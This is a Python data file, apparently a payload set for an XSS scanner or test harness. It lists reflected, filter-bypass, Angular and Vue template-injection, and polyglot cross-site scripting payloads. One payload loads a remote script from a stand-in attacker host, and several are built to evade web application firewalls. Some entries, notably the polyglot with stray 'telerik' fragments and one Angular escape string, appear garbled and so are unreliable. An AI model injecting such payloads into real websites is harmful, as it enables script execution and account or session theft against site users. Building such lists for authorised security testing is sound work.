"""
XSS (Cross-Site Scripting) Payload Dataset
Comprehensive payloads covering:
- Reflected XSS (basic and advanced)
- DOM-based XSS triggers
- Filter/WAF bypass techniques
- Context-specific (attribute, JS, URL)
- Framework-specific (Angular, React, Vue)
"""

# ──────────────────────────────────────────────
# REFLECTED XSS — Basic payloads
# ──────────────────────────────────────────────
REFLECTED = [
    # Script tag
    '<script>alert(1)</script>',
    '<script>alert("XSS")</script>',
    '<script>alert(String.fromCharCode(88,83,83))</script>',
    '<script src=//evil.com/x.js></script>',
    # Event handlers
    '<img src=x onerror=alert(1)>',
    '<img/src=x onerror=alert(1)>',
    '<img src=x onerror="alert(1)">',
    '<svg onload=alert(1)>',
    '<svg/onload=alert(1)>',
    '<body onload=alert(1)>',
    '<input onfocus=alert(1) autofocus>',
    '<marquee onstart=alert(1)>',
    '<video src=x onerror=alert(1)>',
    '<audio src=x onerror=alert(1)>',
    '<details open ontoggle=alert(1)>',
    '<iframe src="javascript:alert(1)">',
    '<object data="javascript:alert(1)">',
    '<embed src="javascript:alert(1)">',
    # Attribute breakout
    '"><script>alert(1)</script>',
    "'-alert(1)-'",
    "'-alert(1)//",
    '" onmouseover="alert(1)"',
    "' onmouseover='alert(1)'",
    '" onfocus="alert(1)" autofocus="',
    '"><img src=x onerror=alert(1)>',
    "'><img src=x onerror=alert(1)>",
]

# ──────────────────────────────────────────────
# WAF BYPASS — Filter evasion payloads
# ──────────────────────────────────────────────
WAF_BYPASS = [
    # Case variation
    '<ScRiPt>alert(1)</sCrIpT>',
    '<IMG SRC=x ONERROR=alert(1)>',
    # Tag nesting/breaking
    '<scr<script>ipt>alert(1)</scr</script>ipt>',
    '<<script>alert(1)//<</script>',
    # Encoding
    '<img src=x onerror="&#97;lert(1)">',
    '<img src=x onerror="&#x61;lert(1)">',
    '<img src=x onerror="\u0061lert(1)">',
    # No parentheses
    '<img src=x onerror=alert`1`>',
    '<svg onload=alert&lpar;1&rpar;>',
    # No quotes/spaces
    '<svg/onload=alert(1)>',
    '<img/src/onerror=alert(1)>',
    # JavaScript URI
    'javascript:alert(1)',
    'java\nscript:alert(1)',
    'java\tscript:alert(1)',
    'jAvAsCrIpT:alert(1)',
    # Data URI
    '<object data="data:text/html,<script>alert(1)</script>">',
    '<iframe src="data:text/html,<script>alert(1)</script>">',
    # SVG variations
    '<svg><script>alert(1)</script></svg>',
    '<svg><animate onbegin=alert(1) attributeName=x>',
    '<svg><set onbegin=alert(1) attributeName=x>',
    # HTML entity bypass
    '&lt;script&gt;alert(1)&lt;/script&gt;',
]

# ──────────────────────────────────────────────
# FRAMEWORK-SPECIFIC — Angular, Vue, etc.
# ──────────────────────────────────────────────
FRAMEWORK = [
    # Angular template injection → XSS
    '{{constructor.constructor("alert(1)")()}}',
    '{{$on.constructor("alert(1)")()}}',
    '{{"a]".constructor.prototype.charAt=[].join;$eval("x]alert(1)//")}}',
    # Vue.js
    '{{_c.constructor("alert(1)")()}}',
    # React dangerouslySetInnerHTML (context-dependent)
    '<div dangerouslySetInnerHTML={{__html:"<img src=x onerror=alert(1)>"}}>',
]

# ──────────────────────────────────────────────
# POLYGLOT — Multi-context payloads
# ──────────────────────────────────────────────
POLYGLOT = [
    "jaVasCript:/*-/*`/*\\`/*'/*\"/**/(/* */oNcliCk=alert() )//%%0telerik%%0d0telerik%0a//</stYle/</titLe/</telerik/</scRipt/--!>\\x3csVg/<sVg/oNloAd=alert()//>\\x3e",
    '"><img src=x onerror=alert(1)>',
    "'-alert(1)-'",
    "</script><script>alert(1)</script>",
    "*/alert(1)/*",
    "*/</script><script>alert(1)</script>/*",
]

# ──────────────────────────────────────────────
# ALL PAYLOADS — Combined for iteration
# ──────────────────────────────────────────────
ALL_PAYLOADS = REFLECTED + WAF_BYPASS + FRAMEWORK + POLYGLOT
